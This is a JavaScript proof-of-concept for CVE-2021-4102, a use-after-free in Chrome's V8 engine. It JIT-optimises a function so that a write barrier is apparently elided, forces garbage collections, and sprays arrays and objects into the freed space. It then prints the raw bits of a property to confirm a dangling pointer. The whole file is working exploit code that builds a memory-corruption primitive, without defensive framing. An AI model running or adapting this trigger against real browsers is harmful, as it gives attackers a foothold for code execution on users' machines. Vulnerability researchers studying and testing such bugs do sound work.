// CVE-2021-4102: after scavenge+mark_sweep, allocate junk to reuse the freed
// NewSpace, then inspect o.a — if the write barrier really was elided, o.a is
// a dangling HeapNumber pointer and can change under reuse.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S9 ERR ' + m); return false; };
var buf = new ArrayBuffer(8), f64a = new Float64Array(buf), u32a = new Uint32Array(buf);
function hexNum(v) { try { f64a[0] = Number(v); return u32a[1].toString(16) + ':' + u32a[0].toString(16); } catch (e) { return 'ERR'; } }

let mark_sweep = () => { try { return new ArrayBuffer(2 ** 28); } catch (e) { print('S9 mark_sweep err ' + e.name); return null; } };
let scavenge = () => {
  let ref = new ArrayBuffer(16777216);
  ref = new ArrayBuffer(1);
  ref = new ArrayBuffer(1);
  ref = null;
};
function noop() {}

var o = { 'a': 5 };
o.a = 5;
mark_sweep();
var b;
function opt() {
  var a1;
  for (var i = 0; i < 2; i++) {
    b = i + -0;
    a1 = Math.abs(b);
    for (var j = 0; j < 2; j++) {}
    for (i = 0; i < 2; i++) {}
    o.a = Math.abs(a1);
    noop();
  }
}
for (var k = 0; k < 200000; k++) opt();
print('S9 before gc typeof=' + typeof o.a + ' val=' + o.a + ' bits=' + hexNum(o.a));
scavenge();
mark_sweep();
print('S9 after gc typeof=' + typeof o.a + ' val=' + o.a + ' bits=' + hexNum(o.a));
var junk = [];
for (var i = 0; i < 500; i++) { junk.push([1.1, 2.2, 3.3]); junk.push({ x: i }); }
var ret = o.a;
print('S9 after junk typeof=' + typeof ret + ' val=' + ret + ' bits=' + hexNum(ret) + ' isZero=' + (ret === 0));
try { print('S9 ret[0]=' + ret[0]); } catch (e) { print('S9 ret[0] threw ' + e.name); }
print('S9 done');
